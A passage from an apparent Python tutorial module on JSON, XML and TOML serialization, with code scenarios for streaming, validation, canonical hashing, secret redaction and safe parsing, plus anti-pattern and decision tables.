from typing import Any, Dict


@dataclass(frozen=True, slots=True)
class MetricPoint:
    name: str
    value: float
    ts_ms: int

    def to_fast_dict(self) -> Dict[str, Any]:
        """Direct shallow dict construction: ~8x faster than dataclasses.asdict()."""
        return {"name": self.name, "value": self.value, "ts_ms": self.ts_ms}
```

### Scenario 32: XML `CDATA` vs Base64 for Binary / HTML Payloads
*Why*: XML reserves `<`, `&`, and `>` and forbids ASCII control characters (`\x00`–`\x08`, `\x0b`, `\x0c`, `\x0e`–`\x1f`) even inside `CDATA`! Binary blobs must always be Base64-encoded; `CDATA` is only for text like HTML/SQL snippets (and must escape `]]>` as `]]]]><![CDATA[>`).

```python
import base64
import xml.etree.ElementTree as ET


def wrap_binary_in_xml(tag: str, payload: bytes) -> str:
    """Safely encodes arbitrary binary bytes inside an XML element using Base64."""
    elem = ET.Element(tag, attrib={"encoding": "base64"})
    elem.text = base64.b64encode(payload).decode("ascii")
    return ET.tostring(elem, encoding="unicode")
```

### Scenario 33: Multi-Layer TOML Config Merger with Secret Redaction for Logging
*Why*: Applications load `base.toml`, overlay `prod.toml`, and log the effective config at startup—without leaking `db_password` or `api_key`.

```python
import tomllib
from copy import deepcopy
from pathlib import Path
from typing import Any, Dict

SENSITIVE_KEYS = {"password", "secret", "token", "api_key", "private_key"}


def deep_merge_dicts(base: Dict[str, Any], override: Dict[str, Any]) -> Dict[str, Any]:
    """Recursively merges `override` into a copy of `base`."""
    merged = deepcopy(base)
    for k, v in override.items():
        if isinstance(v, dict) and isinstance(merged.get(k), dict):
            merged[k] = deep_merge_dicts(merged[k], v)
        else:
            merged[k] = deepcopy(v)
    return merged


def redact_config_secrets(cfg: Any) -> Any:
    """Recursively masks sensitive keys before logging or exporting config."""
    if isinstance(cfg, dict):
        return {
            k: ("***REDACTED***" if any(s in k.lower() for s in SENSITIVE_KEYS) else redact_config_secrets(v))
            for k, v in cfg.items()
        }
    if isinstance(cfg, list):
        return [redact_config_secrets(item) for item in cfg]
    return cfg


def load_layered_toml(base_path: Path, env_path: Path | None = None) -> Dict[str, Any]:
    with open(base_path, "rb") as f:
        cfg = tomllib.load(f)
    if env_path and env_path.exists():
        with open(env_path, "rb") as f:
            cfg = deep_merge_dicts(cfg, tomllib.load(f))
    return cfg
```

### Scenario 34: JSONL Checksummed Batch Envelope (Integrity + Compression + Schema Version)
*Why*: Wraps serialized records with a schema version and SHA-256 digest so consumers detect truncation or schema drift immediately.

```python
import hashlib
import json
from typing import Any, Dict, List


def create_signed_envelope(schema_version: str, records: List[Dict[str, Any]]) -> bytes:
    """Creates a canonical JSON envelope containing a SHA-256 integrity checksum."""
    body_bytes = json.dumps(records, sort_keys=True, separators=(",", ":"), allow_nan=False).encode("utf-8")
    digest = hashlib.sha256(body_bytes).hexdigest()
    envelope = {
        "schema": schema_version,
        "count": len(records),
        "sha256": digest,
        "records": records,
    }
    return json.dumps(envelope, sort_keys=True, separators=(",", ":"), allow_nan=False).encode("utf-8")
```

### Scenario 35: Benchmarking `json` vs `orjson` vs `pickle` on Realistic Payloads
*Why*: Measures real serialization + deserialization latency and output byte size on your actual production payload shape.

```python
import json
import pickle
import time
from typing import Any, Dict


def benchmark_serializers(sample_obj: Any, iterations: int = 1000) -> Dict[str, Dict[str, float]]:
    """Compares stdlib json, pickle, and orjson (if installed) on `sample_obj`."""
    results: Dict[str, Dict[str, float]] = {}

    t0 = time.perf_counter()
    for _ in range(iterations):
        b = json.dumps(sample_obj, separators=(",", ":"), allow_nan=False).encode("utf-8")
        json.loads(b)
    results["stdlib_json"] = {"total_ms": round((time.perf_counter() - t0) * 1000, 2), "bytes": float(len(b))}

    t1 = time.perf_counter()
    for _ in range(iterations):
        p = pickle.dumps(sample_obj, protocol=pickle.HIGHEST_PROTOCOL)
        pickle.loads(p)
    results["pickle_p5"] = {"total_ms": round((time.perf_counter() - t1) * 1000, 2), "bytes": float(len(p))}

    try:
        import orjson  # type: ignore[import-not-found]
        t2 = time.perf_counter()
        for _ in range(iterations):
            ob = orjson.dumps(sample_obj)
            orjson.loads(ob)
        results["orjson"] = {"total_ms": round((time.perf_counter() - t2) * 1000, 2), "bytes": float(len(ob))}
    except ImportError:
        pass

    return results
```

---

### Table 5: Serialization Anti-Patterns vs Production Fixes

| Anti-Pattern | Failure Mode | Production Fix |
| :--- | :--- | :--- |
| `pickle.loads(untrusted_bytes)` | Arbitrary Remote Code Execution (RCE) | Use `json` / `orjson` / `msgspec` + schema validation |
| `yaml.load(data, Loader=yaml.Loader)` | RCE via `!!python/object/apply` | Use `yaml.safe_load()` with payload size cap |
| `ET.fromstring(untrusted_xml)` | Billion Laughs / XXE DoS | Use `defusedxml` or `lxml` with `resolve_entities=False, no_network=True` |
| `json.loads(huge_400mb_file)` | 10x–15x RAM expansion -> `OOMKilled` | Stream NDJSON line-by-line or `iterparse` + `clear()` |
| `json.dumps(metrics)` with default `allow_nan=True` | Emits invalid `NaN`/`Infinity` breaking JS/Postgres | Always set `allow_nan=False` |
| `json.loads(money_json)` with default `float` | Binary rounding drift (`0.1 + 0.2 != 0.3`) | Pass `parse_float=Decimal` and encode money as strings/cents |
| `lxml` `iterparse` calling only `elem.clear()` | Leaks empty sibling shells until OOM | Also run `while elem.getprevious() is not None: del elem.getparent()[0]` |
| `int64` IDs as JSON numbers | JS `Number` corrupts IDs `> 2^53 - 1` | Serialize 64-bit IDs as JSON strings |

### Quick Diagnostic Checklist for Serialization Code
1. **Is untrusted input parsed safely?** No `pickle`, no `yaml.load`, no raw `lxml`/`ElementTree` without `defusedxml` or entity/network disabling.
2. **Are `NaN` and `Infinity` blocked?** Set `allow_nan=False` on `json.dumps`.
3. **Is financial math exact?** Use `Decimal` (`parse_float=Decimal`) or integer minor units (`cents`).
4. **Are large files streamed?** Use NDJSON or `iterparse` with sibling cleanup rather than loading multi-hundred-MB DOMs.
5. **Is signing canonical?** Use `sort_keys=True, separators=(",", ":"), allow_nan=False` before computing HMAC/SHA-256.

---

## 🏗️ Complete Reference Architecture: Streaming XML Writer, Schema-Checked NDJSON Gatekeeper & Binary Formats

### Scenario 36: Streaming Multi-GB XML Output with `lxml.etree.xmlfile` (Constant RAM)
*Why*: `ET.tostring(root)` builds the entire XML DOM in RAM before writing a single byte. `lxml.etree.xmlfile` (or an incremental buffered writer) streams XML tags directly to disk in $O(1)$ memory!

```python
from pathlib import Path
from typing import Dict, Iterable


def stream_write_large_xml(out_path: Path, rows: Iterable[Dict[str, str]]) -> int:
    """Writes millions of <Record> elements directly to disk in O(1) RAM."""
    try:
        from lxml import etree  # type: ignore[import-not-found]
        count = 0
        with etree.xmlfile(str(out_path), encoding="utf-8") as xf:
            xf.write_declaration()
            with xf.element("Records"):
                for row in rows:
                    with xf.element("Record", id=row.get("id", "")):
                        for k, v in row.items():
                            if k != "id":
                                el = etree.Element(k)
                                el.text = v
                                xf.write(el)
                    count += 1
        return count
    except ImportError:
        # Stdlib fallback using xml.sax.saxutils.XMLGenerator (also O(1) RAM!)
        from xml.sax.saxutils import XMLGenerator
        count = 0
        with open(out_path, "w", encoding="utf-8", buffering=65536) as f:
            gen = XMLGenerator(f, encoding="utf-8")
            gen.startDocument()
            gen.startElement("Records", {})
            for row in rows:
                gen.startElement("Record", {"id": row.get("id", "")})
                for k, v in row.items():
                    if k != "id":
                        gen.startElement(k, {})
                        gen.characters(v)
                        gen.endElement(k)
                gen.endElement("Record")
                count += 1
            gen.endElement("Records")
            gen.endDocument()
        return count
```

### Scenario 37: `json.JSONDecoder` Custom `object_hook` for Automatic ISO-Date & Decimal Hydration
*Why*: Hydrates typed domain values in a single `json.loads()` pass when reading trusted internal JSON documents.

```python
import json
import re
from datetime import datetime
from decimal import Decimal
from typing import Any, Dict

ISO_DT_RE = re.compile(r"^\d{4}-\d{2}-\d{2}T\d{2}:\d{2}:\d{2}(?:\.\d+)?(?:Z|[+-]\d{2}:\d{2})$")


def hydrate_domain_json(raw_json: str) -> Any:
    """Hydrates ISO-8601 strings to datetime and floats to Decimal in one pass."""
    def _hook(obj: Dict[str, Any]) -> Dict[str, Any]:
        for k, v in obj.items():
            if isinstance(v, str) and ISO_DT_RE.match(v):
                obj[k] = datetime.fromisoformat(v.replace("Z", "+00:00"))
        return obj

    return json.loads(raw_json, parse_float=Decimal, object_hook=_hook)
```

### Scenario 38: Validating & Quarantine-Routing an Untrusted NDJSON Ingestion Stream
*Why*: In production ETL, one malformed JSON line in a 1-million-line batch shouldn't abort the whole batch—route bad lines to a Dead-Letter Queue (DLQ) with exact line numbers and error reasons.

```python
import json
from dataclasses import dataclass
from pathlib import Path
from typing import Any, Dict, Tuple


@dataclass(frozen=True, slots=True)
class IngestStats:
    accepted: int
    rejected: int


def ingest_ndjson_with_dlq(
    src_path: Path,
    valid_out: Path,
    dlq_out: Path,
    required_keys: set[str],
) -> IngestStats:
    """Streams untrusted NDJSON, validates required keys, and splits valid vs DLQ."""
    accepted = 0
    rejected = 0

    with (
        open(src_path, "r", encoding="utf-8") as f_in,
        open(valid_out, "w", encoding="utf-8", buffering=65536) as f_ok,
        open(dlq_out, "w", encoding="utf-8", buffering=65536) as f_dlq,
    ):
        for line_no, raw in enumerate(f_in, start=1):
            stripped = raw.strip()
            if not stripped:
                continue
            try:
                doc = json.loads(stripped)
                if not isinstance(doc, dict):
                    raise TypeError("Top-level JSON value must be an object")
                missing = required_keys - set(doc)
                if missing:
                    raise ValueError(f"Missing keys: {sorted(missing)}")
                f_ok.write(json.dumps(doc, allow_nan=False, separators=(",", ":")) + "\n")
                accepted += 1
            except Exception as exc:
                dlq_rec = {"line": line_no, "error": str(exc), "raw": stripped[:500]}
                f_dlq.write(json.dumps(dlq_rec, separators=(",", ":")) + "\n")
                rejected += 1

    return IngestStats(accepted=accepted, rejected=rejected)
```

### Scenario 39: XML Canonicalization / Deterministic Attribute Ordering for Diffs & Signing
*Why*: `<item b="2" a="1"/>` and `<item a="1" b="2"/>` are semantically identical XML, but raw string hashing treats them as different. `ElementTree.canonicalize()` (Python 3.8+, C14N 2.0) normalizes attribute order, whitespace, and namespaces deterministically!

```python
import hashlib
import xml.etree.ElementTree as ET


def xml_c14n_sha256(xml_text: str) -> str:
    """Computes a deterministic SHA-256 over C14N-canonicalized XML (Python 3.8+)."""
    canonical_xml = ET.canonicalize(xml_text, with_comments=False)
    return hashlib.sha256(canonical_xml.encode("utf-8")).hexdigest()
```

### Scenario 40: Compact Binary Serialization (`msgpack` / `cbor2`) vs `json` Trade-Offs
*Why*: When transferring binary `bytes`, `datetime`, or dense numeric telemetry over Kafka/Redis/gRPC, JSON Base64-inflates binary blobs by 33% and parses numbers as text.

| Feature | JSON / `orjson` | MessagePack (`msgpack`) | CBOR (`cbor2`) | Protobuf |
| :--- | :---: | :---: | :---: | :---: |
| Schema-less? | Yes | Yes | Yes | No (`.proto` required) |
| Native `bytes`? | No (Base64 +33%) | **Yes** | **Yes** | **Yes** |
| Native `datetime` / `Decimal` tags? | No (strings) | Extension types | **Built-in RFC 8949 tags** | `Timestamp` well-known type |
| Browser-native? | **Yes** | Library needed | Library needed | Library needed |

### Scenario 41: Detecting Circular References Before `json.dumps()` (`check_circular=True`)
*Why*: Self-referential dicts (`a = {}; a["self"] = a`) raise `ValueError: Circular reference detected` when `check_circular=True` (default). Setting `check_circular=False` skips the tracking set for a small speedup, **but** causes infinite C recursion (`RecursionError` or stack crash) if a cycle exists!

```python
import json
from typing import Any


def safe_dumps_with_cycle_guard(obj: Any) -> str:
    """Keeps check_circular=True and replaces cycles gracefully if needed."""
    try:
        return json.dumps(obj, allow_nan=False, check_circular=True)
    except ValueError as exc:
        if "Circular reference" in str(exc):
            raise ValueError("Cannot serialize cyclic object graph to JSON") from exc
        raise
```

### Scenario 42: Stripping XML Comments & Processing Instructions (`<?xml-stylesheet ...?>`)
*Why*: Untrusted XML documents may embed `<?...?>` processing instructions or verbose comments that confuse downstream parsers or leak internal metadata.

```python
import xml.etree.ElementTree as ET


def strip_xml_comments_and_pis(xml_text: str) -> str:
    """Parses XML safely and returns canonical XML without comments or PIs."""
    import defusedxml.ElementTree as SafeET  # type: ignore[import-not-found]

    root = SafeET.fromstring(xml_text)
    raw = ET.tostring(root, encoding="unicode")
    return ET.canonicalize(raw, with_comments=False)
```

### Scenario 43: `json.tool` Equivalent Programmatic Formatter & Diff-Ready Normalizer
*Why*: Normalizing messy JSON files in CI pre-commit hooks (`indent=2`, `sort_keys=True`, trailing newline) so `git diff` only shows semantic changes.

```python
import json
from pathlib import Path


def normalize_json_file_inplace(path: Path) -> bool:
    """Formats a JSON file deterministically; returns True if content changed."""
    original = path.read_text(encoding="utf-8")
    parsed = json.loads(original)
    formatted = json.dumps(parsed, indent=2, sort_keys=True, ensure_ascii=False, allow_nan=False) + "\n"
    if formatted == original:
        return False
    path.write_text(formatted, encoding="utf-8")
    return True
```

### Scenario 44: End-to-End Multi-Format Event Gateway (JSON / XML / TOML -> Validated NDJSON)
*Why*: Ties together `defusedxml`, `tomllib`, `json`, `Decimal`, and canonical SHA-256 checksums into a unified ingestion gateway.

```python
import hashlib
import json
import tomllib
from decimal import Decimal
from typing import Any, Dict


def ingest_to_canonical_event(raw_payload: bytes, content_type: str) -> Dict[str, Any]:
    """
    Normalizes application/json, application/xml, or application/toml into a
    canonical event dict with a SHA-256 content fingerprint.
    """
    ct = content_type.split(";", 1)[0].strip().lower()
    if ct == "application/json":
        data = json.loads(raw_payload.decode("utf-8"), parse_float=Decimal)
    elif ct == "application/toml":
        data = tomllib.loads(raw_payload.decode("utf-8"))
    elif ct in ("application/xml", "text/xml"):
        import defusedxml.ElementTree as SafeET  # type: ignore[import-not-found]
        root = SafeET.fromstring(raw_payload)
        data = {root.tag: {child.tag: (child.text or "").strip() for child in root}}
    else:
        raise ValueError(f"Unsupported Content-Type: {content_type}")

    canonical = json.dumps(
        data,
        sort_keys=True,
        separators=(",", ":"),
        allow_nan=False,
        default=str,
    ).encode("utf-8")
    return {
        "content_type": ct,
        "sha256": hashlib.sha256(canonical).hexdigest(),
        "payload": json.loads(canonical.decode("utf-8")),
    }
```

### Table 6: `json` / `xml` / `toml` Quick Decision Matrix

| Need | Recommended Tool | Key Flag / Setting |
| :--- | :--- | :--- |
| Fast web API JSON | `orjson` | `OPT_SORT_KEYS \| OPT_UTC_Z` |
| Zero-dependency API JSON | `json` | `allow_nan=False, separators=(",", ":")` |
| Financial amounts in JSON | `json.loads` | `parse_float=Decimal` |
| Multi-GB JSON logs | NDJSON + `open()` loop | 1 JSON object per line |
| Untrusted XML / SVG | `defusedxml` | Blocks DTD, XXE, Billion Laughs |
| Multi-GB trusted XML | `lxml.etree.iterparse` | `resolve_entities=False` + `del elem.getparent()[0]` |
| App/build config | `tomllib` (3.11+) | Open file in `"rb"` mode |

### Scenario 45: `ElementTree` XPath Subset Limits (`findall`) vs Full `lxml` XPath 1.0
*Why*: Stdlib `ElementTree.findall()` only supports a tiny subset of XPath (no `text()`, no `contains()`, no `or` predicates, no `parent::`). Knowing the boundary avoids `SyntaxError: invalid predicate` in production.

```python
import xml.etree.ElementTree as ET
from typing import List


def stdlib_element_queries(xml_text: str) -> List[str]:
    """Demonstrates valid stdlib ElementTree ElementPath predicates."""
    import defusedxml.ElementTree as SafeET  # type: ignore[import-not-found]

    root = SafeET.fromstring(xml_text)
    # Supported in stdlib: tag[@attr='val'], tag[subtag], tag[1], .//tag
    return [el.text or "" for el in root.findall(".//item[@status='active']/name")]
```

### Scenario 46: `json.loads()` `parse_int` Validation Against Integer-DoS (`sys.set_int_max_str_digits`)
*Why*: Python 3.11+ limits `int("9" * 5000)` to **4,300 digits** (`ValueError: Exceeds the limit (4300 digits) for integer string conversion`) to prevent quadratic $O(n^2)$ CPU DoS in `json.loads('{"x": 9999...}')`!

```python
import json
import sys
from typing import Any


def parse_json_with_int_guard(raw_json: str, max_int_digits: int = 100) -> Any:
    """Enforces an even stricter integer digit cap than CPython's 4300-digit default."""
    def _bounded_int(s: str) -> int:
        if len(s) > max_int_digits:
            raise ValueError(f"Integer literal too large ({len(s)} digits > {max_int_digits})")
        return int(s)

    return json.loads(raw_json, parse_int=_bounded_int)
```

### Scenario 47: `tomllib` Read-Only Limitation & Writing TOML Safely (`tomli-w`)
*Why*: Python 3.11+ `tomllib` only **reads** TOML (`load`/`loads`). To write TOML configs programmatically, use `tomli_w.dumps()` (or format simple flat tables carefully, escaping strings with `json.dumps(val)`).

```python
from typing import Dict


def render_flat_toml_section(section: str, values: Dict[str, str | int | bool]) -> str:
    """Renders a simple TOML [section] without external dependencies."""
    import json
    lines = [f"[{section}]"]
    for k, v in sorted(values.items()):
        if isinstance(v, bool):
            lines.append(f"{k} = {'true' if v else 'false'}")
        elif isinstance(v, int):
            lines.append(f"{k} = {v}")
        else:
            lines.append(f"{k} = {json.dumps(str(v))}")
    return "\n".join(lines) + "\n"
```

### Table 7: `tomllib` Type Mapping (TOML -> Python)

| TOML Syntax | Python Type | Notes |
| :--- | :--- | :--- |
| `key = "val"` | `str` | Supports basic (`"..."`), literal (`'...'`), and multi-line strings |
| `port = 8080` | `int` | Underscores allowed (`1_000_000`); hex/oct/bin supported |
| `ratio = 0.75` | `float` | Pass `parse_float=Decimal` to `tomllib.loads()` for exact decimals |
| `enabled = true` | `bool` | Lowercase `true`/`false` only |
| `ts = 2026-12-19T14:33:00Z` | `datetime.datetime` | Native aware `datetime` (or `date`/`time` for local dates/times) |
| `[section]` / `[[array]]` | `dict` / `list[dict]` | `[a.b]` creates nested dicts; `[[items]]` appends to a list of dicts |

### Scenario 48: Validating TOML `float` Fields with `parse_float=Decimal`
*Why*: Just like `json.loads`, `tomllib.loads()` accepts `parse_float=Decimal` so tax rates or prices in `.toml` config files don't suffer IEEE 754 rounding drift!

```python
import tomllib
from decimal import Decimal
from typing import Any, Dict


def load_toml_exact_decimals(raw_toml: str) -> Dict[str, Any]:
    """Parses TOML with exact Decimal representation for floating-point numbers."""
    return tomllib.loads(raw_toml, parse_float=Decimal)
```

### Scenario 49: `XMLPullParser` — Non-Blocking Incremental XML Parsing for `asyncio` / Socket Chunks
*Why*: `iterparse()` blocks on `file.read()`. When reading XML chunks from an `asyncio` stream or HTTP response, `xml.etree.ElementTree.XMLPullParser` lets you `.feed(chunk)` and drain `.read_events()` without blocking!

```python
import xml.etree.ElementTree as ET
from typing import Iterable, List


def pull_parse_xml_chunks(chunks: Iterable[bytes], target_tag: str) -> List[str]:
    """Incrementally parses XML from non-blocking byte chunks using XMLPullParser."""
    parser = ET.XMLPullParser(events=("end",))
    results: List[str] = []
    for chunk in chunks:
        parser.feed(chunk)
        for _event, elem in parser.read_events():
            if elem.tag == target_tag:
                results.append((elem.text or "").strip())
                elem.clear()
    parser.close()
    return results
```

---

| [⬅️ Module 06: Datetime, Regex & Logging](06_datetime_regex_logging_and_daily_utils.md) | [🏠 Roadmap](00_README_learning_roadmap.md) | [Module 08: Cryptography & Secrets Security ➡️](08_cryptography_and_secrets_security.md) |
| :--- | :---: | ---: |
